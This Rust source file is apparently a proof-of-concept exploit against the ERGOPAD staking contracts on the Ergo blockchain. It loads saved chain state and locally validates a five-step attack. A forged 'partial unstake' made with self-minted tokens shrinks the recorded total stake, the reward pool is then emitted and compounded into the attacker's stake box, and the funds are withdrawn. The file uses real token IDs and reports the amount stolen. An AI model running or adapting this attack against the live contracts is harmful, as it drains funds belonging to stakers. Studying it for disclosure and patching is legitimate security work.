use std::convert::{TryFrom, TryInto};
use std::fs;

use ergo_lib::chain::ergo_state_context::ErgoStateContext;
use ergo_lib::chain::parameters::Parameters;
use ergo_lib::chain::transaction::input::prover_result::ProverResult;
use ergo_lib::chain::transaction::{Input, Transaction, TxId};
use ergo_lib::ergo_chain_types::{Digest32, Header, PreHeader};
use ergo_lib::ergotree_interpreter::sigma_protocol::prover::{ContextExtension, ProofBytes};
use ergo_lib::ergotree_ir::chain::ergo_box::box_value::BoxValue;
use ergo_lib::ergotree_ir::chain::ergo_box::{
    BoxTokens, ErgoBox, ErgoBoxCandidate, NonMandatoryRegisters,
};
use ergo_lib::ergotree_ir::chain::token::{Token, TokenAmount, TokenId};
use ergo_lib::ergotree_ir::ergo_tree::ErgoTree;
use ergo_lib::ergotree_ir::mir::constant::Constant;
use ergo_lib::ergotree_ir::serialization::SigmaSerializable;
use ergo_lib::wallet::tx_context::TransactionContext;

const H: u32 = 1_948_201;

fn read_json<T: serde::de::DeserializeOwned>(path: &str) -> T {
    let s = fs::read_to_string(path).unwrap_or_else(|e| panic!("read {path}: {e}"));
    serde_json::from_str(&s).unwrap_or_else(|e| panic!("parse {path}: {e}"))
}

fn token_id(hexstr: &str) -> TokenId {
    TokenId::from(Digest32::try_from(hexstr.to_string()).unwrap())
}

fn make_tokens(pairs: &[(TokenId, u64)]) -> Option<BoxTokens> {
    if pairs.is_empty() {
        return None;
    }
    let v: Vec<Token> = pairs
        .iter()
        .map(|(id, amt)| Token {
            token_id: *id,
            amount: TokenAmount::try_from(*amt).unwrap(),
        })
        .collect();
    Some(BoxTokens::from_vec(v).expect("tokens bound"))
}

fn make_tree(hexstr: &str) -> ErgoTree {
    let bytes = hex::decode(hexstr).expect("hex tree");
    ErgoTree::sigma_parse_bytes(&bytes).expect("parse tree")
}

fn regs(constants: Vec<Constant>) -> NonMandatoryRegisters {
    NonMandatoryRegisters::try_from(constants).expect("registers")
}

fn mk_box(
    value: u64,
    tree: &ErgoTree,
    tokens: &[(TokenId, u64)],
    registers: NonMandatoryRegisters,
    height: u32,
    tx_id: TxId,
    index: u16,
) -> ErgoBox {
    ErgoBox::new(
        BoxValue::new(value).unwrap(),
        tree.clone(),
        make_tokens(tokens),
        registers,
        height,
        tx_id,
        index,
    )
    .expect("box")
}

fn candidate(
    value: u64,
    tree: &ErgoTree,
    tokens: &[(TokenId, u64)],
    registers: NonMandatoryRegisters,
    height: u32,
) -> ErgoBoxCandidate {
    ErgoBoxCandidate {
        value: BoxValue::new(value).unwrap(),
        ergo_tree: tree.clone(),
        tokens: make_tokens(tokens),
        additional_registers: registers,
        creation_height: height,
    }
}

fn validate(
    name: &str,
    boxes: Vec<ErgoBox>,
    outputs: Vec<ErgoBoxCandidate>,
    state: &ErgoStateContext,
) -> Transaction {
    let inputs: Vec<Input> = boxes
        .iter()
        .map(|b| Input {
            box_id: b.box_id(),
            spending_proof: ProverResult {
                proof: ProofBytes::Empty,
                extension: ContextExtension::empty(),
            },
        })
        .collect();
    let tx = Transaction::new_from_vec(inputs, vec![], outputs)
        .unwrap_or_else(|e| panic!("{name} build: {e:?}"));
    let ctx = TransactionContext::new(tx.clone(), boxes.clone(), vec![])
        .unwrap_or_else(|e| panic!("{name} ctx: {e:?}"));
    match ctx.validate(state) {
        Ok(()) => println!("STEP {name}: VALID tx_id={}", tx.id()),
        Err(e) => {
            let msg = match &e {
                ergo_lib::chain::transaction::ergo_transaction::TxValidationError::ReducedToFalse(
                    i,
                    r,
                ) => format!("ReducedToFalse input={i} result={}", r.result),
                _ => format!("{e}"),
            };
            panic!("STEP {name}: INVALID {msg}");
        }
    }
    tx
}

fn main() {
    let data = "../poc-data";
    let state_box: ErgoBox = read_json(&format!("{data}/stakeState.json"));
    let pool_box: ErgoBox = read_json(&format!("{data}/stakePool.json"));
    let emission_box: ErgoBox = read_json(&format!("{data}/emission.json"));
    let headers: Vec<Header> = read_json(&format!("{data}/headers_node.json"));
    let info: serde_json::Value = read_json(&format!("{data}/info_node.json"));
    let params: Parameters = serde_json::from_value(info["parameters"].clone()).expect("params");

    let mut pre: PreHeader = headers[0].clone().into();
    pre.height = headers[0].height + 1;
    pre.timestamp = headers[0].timestamp + 1;
    let headers_arr: [Header; 10] = headers.clone().try_into().expect("10 headers");
    let state_ctx = ErgoStateContext::new(pre.clone(), headers_arr, params);

    let state_tree = state_box.ergo_tree.clone();
    let pool_tree = pool_box.ergo_tree.clone();
    let emission_tree = emission_box.ergo_tree.clone();
    let stake_tree = make_tree(fs::read_to_string(format!("{data}/stakeTree.hex")).unwrap().trim());
    let true_tree = make_tree("10010101d17300");

    // Token IDs
    let state_nft = token_id("05cde13424a7972fbcd0b43fccbb5e501b1f75302175178fc86d8f243f3f3125");
    let pool_nft = token_id("0d01f2f0b3254b4a1731e1b61ad77641fe54de2bd68d1c6fc1ae4e7e9ddfb212");
    let emission_nft = token_id("0549ea3374a36b7a22a803766af732e61798463c3332c5f6d86c8ab9195eed59");
    let stake_token = token_id("1028de73d018f0c9a374b71555c5b8f1390994f2f41633e7b9d68f77735782ee");
    let ergopad_id = token_id("d71693c49a84fbbecd4908c94813b46514b18b67a99952dc1e6e4791556de413");
    let fake0 = token_id("0000000000000000000000000000000000000000000000000000000000000001");
    let fake1 = token_id("0000000000000000000000000000000000000000000000000000000000000002");

    // Current values
    let state_total = 24_514_691_332i64;
    let state_checkpoint = 1095i64;
    let state_stakers = 1774i64;
    let last_ts = 1_740_595_860_900i64;
    let cycle = 86_400_000i64;
    let pool_emission_per_cycle = 29_300_000i64;
    let pool_balance = 18_084_994u64;
    let emission_balance = 1076u64;

    let stake_time = (pre.timestamp as i64) - 1000;

    // ---------------- Step 0: permissionless normal stake of 1000 units ERGOPAD ----------------
    let state0_id = state_box.box_id();
    let stake_deposit = 1000u64;
    let user_stake = mk_box(
        10_000_000,
        &true_tree,
        &[(ergopad_id, stake_deposit)],
        regs(vec![]),
        H,
        TxId::zero(),
        0,
    );
    let state1_after_stake = candidate(
        1_000_000,
        &state_tree,
        &[
            (state_nft, 1),
            (stake_token, 999_998_226 - 1),
        ],
        regs(vec![
            Constant::from(vec![
                state_total + stake_deposit as i64,
                state_checkpoint,
                state_stakers + 1,
                last_ts,
                cycle,
            ]),
        ]),
        H,
    );
    let stake_out_cand = candidate(
        1_000_000,
        &stake_tree,
        &[(stake_token, 1), (ergopad_id, stake_deposit)],
        regs(vec![
            Constant::from(vec![state_checkpoint, stake_time]),
            Constant::from(state0_id.as_ref().to_vec()),
        ]),
        H,
    );
    let key_out_cand = candidate(
        1_000_000,
        &true_tree,
        &[(TokenId::from(state0_id), 1)],
        regs(vec![]),
        H,
    );
    let change0 = candidate(8_000_000, &true_tree, &[], regs(vec![]), H);
    let tx0 = validate(
        "0_stake",
        vec![state_box.clone(), user_stake],
        vec![state1_after_stake, stake_out_cand, key_out_cand, change0],
        &state_ctx,
    );
    let state_after_stake = tx0.outputs.get(0).unwrap().clone();
    let stake_box = tx0.outputs.get(1).unwrap().clone();
    let key_box = tx0.outputs.get(2).unwrap().clone();
    println!(
        "  stake_box_id={} key_box_id={} state1_id={}",
        stake_box.box_id(),
        key_box.box_id(),
        state_after_stake.box_id()
    );

    // ---------------- Step 1: fake partial unstake manipulating SELF.R4[0] ----------------
    let fake_amount = 30_000_000_000u64;
    let fake_box = mk_box(
        1_000_000,
        &true_tree,
        &[(fake0, 1), (fake1, fake_amount)],
        regs(vec![
            Constant::from(vec![state_checkpoint, 0i64]),
            Constant::from(ergopad_id.as_ref().to_vec()),
        ]),
        H,
        TxId::zero(),
        0,
    );
    let wallet_box = mk_box(
        2_000_000,
        &true_tree,
        &[(ergopad_id, 1)],
        regs(vec![]),
        H,
        TxId::zero(),
        0,
    );
    let target_total = 1000i64;
    let unstaked = (state_total + stake_deposit as i64) - target_total;
    let remaining_fake = (fake_amount as i64) - unstaked;
    let state_after_fake = candidate(
        1_000_000,
        &state_tree,
        &[(state_nft, 1), (stake_token, 999_998_225)],
        regs(vec![Constant::from(vec![
            target_total,
            state_checkpoint,
            state_stakers + 1,
            last_ts,
            cycle,
        ])]),
        H,
    );
    let user_fake_out = candidate(
        2_000_000,
        &true_tree,
        &[(fake1, unstaked as u64), (ergopad_id, 1)],
        regs(vec![]),
        H,
    );
    let partial_out = candidate(
        1_000_000,
        &true_tree,
        &[(fake0, 1), (fake1, remaining_fake as u64)],
        regs(vec![Constant::from(vec![state_checkpoint, 0i64])]),
        H,
    );
    let tx1 = validate(
        "1_fake_unstake_lower_total",
        vec![state_after_stake.clone(), fake_box, wallet_box],
        vec![state_after_fake, user_fake_out, partial_out],
        &state_ctx,
    );
    let state_after_fake = tx1.outputs.get(0).unwrap().clone();
    println!(
        "  state_after_fake_id={} total=1000 unstaked={} fake_remaining={}",
        state_after_fake.box_id(),
        unstaked,
        remaining_fake
    );

    // ---------------- Step 2: public emit drains stake pool into emission box ----------------
    let remaining_and_dust = (pool_balance + emission_balance) as i64;
    let new_emission_amount = pool_emission_per_cycle.min(remaining_and_dust);
    let state_after_emit = candidate(
        1_000_000,
        &state_tree,
        &[(state_nft, 1), (stake_token, 999_998_225)],
        regs(vec![Constant::from(vec![
            target_total + pool_emission_per_cycle - emission_balance as i64,
            state_checkpoint + 1,
            state_stakers + 1,
            last_ts + cycle,
            cycle,
        ])]),
        H,
    );
    let pool_after_emit = candidate(
        1_000_000,
        &pool_tree,
        &[(pool_nft, 1)],
        regs(vec![Constant::from(vec![pool_emission_per_cycle])]),
        H,
    );
    let emission_after_emit = candidate(
        1_000_000,
        &emission_tree,
        &[(emission_nft, 1), (ergopad_id, new_emission_amount as u64)],
        regs(vec![Constant::from(vec![
            target_total,
            state_checkpoint,
            state_stakers + 1,
            new_emission_amount,
        ])]),
        H,
    );
    let tx2 = validate(
        "2_emit_drain_pool",
        vec![state_after_fake, pool_box.clone(), emission_box.clone()],
        vec![state_after_emit, pool_after_emit, emission_after_emit],
        &state_ctx,
    );
    let state_after_emit_box = tx2.outputs.get(0).unwrap().clone();
    let emission_after_emit_box = tx2.outputs.get(2).unwrap().clone();
    println!(
        "  emission_amount_after_emit={} emission_tokens={:?}",
        new_emission_amount,
        emission_after_emit_box.tokens.as_ref().map(|t| t.as_vec().len())
    );

    // ---------------- Step 3: compound drains emission box to attacker stake box ----------------
    let dummy_box = mk_box(
        1_000_000,
        &true_tree,
        &[],
        regs(vec![]),
        H,
        TxId::zero(),
        0,
    );
    let reward = (stake_deposit as i64) * new_emission_amount / target_total;
    let emission_after_compound = candidate(
        1_000_000,
        &emission_tree,
        &[(emission_nft, 1)],
        regs(vec![Constant::from(vec![
            target_total,
            state_checkpoint,
            state_stakers, // 1775 - 1
            new_emission_amount,
        ])]),
        H,
    );
    let stake_after_compound = candidate(
        1_000_000,
        &stake_tree,
        &[
            (stake_token, 1),
            (ergopad_id, stake_deposit + reward as u64),
        ],
        regs(vec![
            Constant::from(vec![state_checkpoint + 1, stake_time]),
            Constant::from(state0_id.as_ref().to_vec()),
        ]),
        H,
    );
    let dummy_change = candidate(1_000_000, &true_tree, &[], regs(vec![]), H);
    let tx3 = validate(
        "3_compound_drain_emission",
        vec![
            emission_after_emit_box,
            stake_box,
            dummy_box,
        ],
        vec![emission_after_compound, stake_after_compound, dummy_change],
        &state_ctx,
    );
    let stake_after_compound_box = tx3.outputs.get(1).unwrap().clone();
    println!(
        "  reward={} stake_after_compound_tokens={:?}",
        reward,
        stake_after_compound_box
            .tokens
            .as_ref()
            .unwrap()
            .as_vec()
            .iter()
            .map(|t| (hex::encode(t.token_id.as_ref()), *t.amount.as_u64()))
            .collect::<Vec<_>>()
    );

    // ---------------- Step 4: unstake and withdraw (immediate 25% penalty burned) ----------------
    let unstake_total = target_total + pool_emission_per_cycle - emission_balance as i64;
    let full_unstaked = stake_deposit + reward as u64;
    let penalty = full_unstaked * 25 / 100;
    let user_receives = full_unstaked - penalty;
    let state_after_unstake = candidate(
        1_000_000,
        &state_tree,
        &[(state_nft, 1), (stake_token, 999_998_225 + 1)],
        regs(vec![Constant::from(vec![
            unstake_total - full_unstaked as i64,
            state_checkpoint + 1,
            state_stakers + 1 - 1,
            last_ts + cycle,
            cycle,
        ])]),
        H,
    );
    let user_unstake_out = candidate(
        1_000_000,
        &true_tree,
        &[(ergopad_id, user_receives)],
        regs(vec![]),
        H,
    );
    let change4 = candidate(1_000_000, &true_tree, &[], regs(vec![]), H);
    let _tx4 = validate(
        "4_unstake_withdraw",
        vec![
            state_after_emit_box,
            stake_after_compound_box,
            key_box,
        ],
        vec![state_after_unstake, user_unstake_out, change4],
        &state_ctx,
    );
    println!(
        "EXPLOIT COMPLETE: attacker withdrawn={} units ({} ERGOPAD) penalty_burned={} units; global state total={}",
        user_receives,
        user_receives as f64 / 100.0,
        penalty,
        unstake_total - full_unstaked as i64
    );
}

fn base64_encode(data: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[((n >> 6) & 63) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(n & 63) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn blake2b256(data: &[u8]) -> Vec<u8> {
    // Use ergo_chain_types' blake2b through a temporary dependency-free implementation
    // of BLAKE2b-256.
    blake2b(data, 32)
}

// Minimal BLAKE2b (RFC 7693) with 32-byte digest.
fn blake2b(data: &[u8], outlen: usize) -> Vec<u8> {
    const IV: [u64; 8] = [
        0x6a09e667f3bcc908,
        0xbb67ae8584caa73b,
        0x3c6ef372fe94f82b,
        0xa54ff53a5f1d36f1,
        0x510e527fade682d1,
        0x9b05688c2b3e6c1f,
        0x1f83d9abfb41bd6b,
        0x5be0cd19137e2179,
    ];
    const SIGMA: [[usize; 16]; 12] = [
        [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15],
        [14, 10, 4, 8, 9, 15, 13, 6, 1, 12, 0, 2, 11, 7, 5, 3],
        [11, 8, 12, 0, 5, 2, 15, 13, 10, 14, 3, 6, 7, 1, 9, 4],
        [7, 9, 3, 1, 13, 12, 11, 14, 2, 6, 5, 10, 4, 0, 15, 8],
        [9, 0, 5, 7, 2, 4, 10, 15, 14, 1, 11, 12, 6, 8, 3, 13],
        [2, 12, 6, 10, 0, 11, 8, 3, 4, 13, 7, 5, 15, 14, 1, 9],
        [12, 5, 1, 15, 14, 13, 4, 10, 0, 7, 6, 3, 9, 2, 8, 11],
        [13, 11, 7, 14, 12, 1, 3, 9, 5, 0, 15, 4, 8, 6, 2, 10],
        [6, 15, 14, 9, 11, 3, 0, 8, 12, 2, 13, 7, 1, 4, 10, 5],
        [10, 2, 8, 4, 7, 6, 1, 5, 15, 11, 9, 14, 3, 12, 13, 0],
        [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15],
        [14, 10, 4, 8, 9, 15, 13, 6, 1, 12, 0, 2, 11, 7, 5, 3],
    ];
    let mut h = IV;
    h[0] ^= 0x01010000 ^ (outlen as u64);
    let mut blocks: Vec<[u8; 128]> = Vec::new();
    if data.is_empty() {
        blocks.push([0u8; 128]);
    } else {
        for chunk in data.chunks(128) {
            let mut b = [0u8; 128];
            b[..chunk.len()].copy_from_slice(chunk);
            blocks.push(b);
        }
        if data.len() % 128 == 0 {
            blocks.push([0u8; 128]);
        }
    }
    let total = blocks.len();
    let mut t: u128 = 0;
    for (i, block) in blocks.iter().enumerate() {
        t += 128u128;
        if i == total - 1 && data.len() % 128 != 0 {
            t = data.len() as u128;
        }
        let mut m = [0u64; 16];
        for j in 0..16 {
            m[j] = u64::from_le_bytes(block[j * 8..j * 8 + 8].try_into().unwrap());
        }
        let mut v = [0u64; 16];
        v[..8].copy_from_slice(&h);
        v[8..].copy_from_slice(&IV);
        v[12] ^= t as u64;
        v[13] ^= (t >> 64) as u64;
        if i == total - 1 {
            v[14] = !v[14];
        }
        fn g(v: &mut [u64; 16], a: usize, b: usize, c: usize, d: usize, x: u64, y: u64) {
            v[a] = v[a].wrapping_add(v[b]).wrapping_add(x);
            v[d] = (v[d] ^ v[a]).rotate_right(32);
            v[c] = v[c].wrapping_add(v[d]);
            v[b] = (v[b] ^ v[c]).rotate_right(24);
            v[a] = v[a].wrapping_add(v[b]).wrapping_add(y);
            v[d] = (v[d] ^ v[a]).rotate_right(16);
            v[c] = v[c].wrapping_add(v[d]);
            v[b] = (v[b] ^ v[c]).rotate_right(63);
        }
        for r in 0..12 {
            let s = SIGMA[r];
            g(&mut v, 0, 4, 8, 12, m[s[0]], m[s[1]]);
            g(&mut v, 1, 5, 9, 13, m[s[2]], m[s[3]]);
            g(&mut v, 2, 6, 10, 14, m[s[4]], m[s[5]]);
            g(&mut v, 3, 7, 11, 15, m[s[6]], m[s[7]]);
            g(&mut v, 0, 5, 10, 15, m[s[8]], m[s[9]]);
            g(&mut v, 1, 6, 11, 12, m[s[10]], m[s[11]]);
            g(&mut v, 2, 7, 8, 13, m[s[12]], m[s[13]]);
            g(&mut v, 3, 4, 9, 14, m[s[14]], m[s[15]]);
        }
        for j in 0..8 {
            h[j] ^= v[j] ^ v[j + 8];
        }
    }
    let mut out = Vec::new();
    for x in h {
        out.extend_from_slice(&x.to_le_bytes());
    }
    out.truncate(outlen);
    out
}
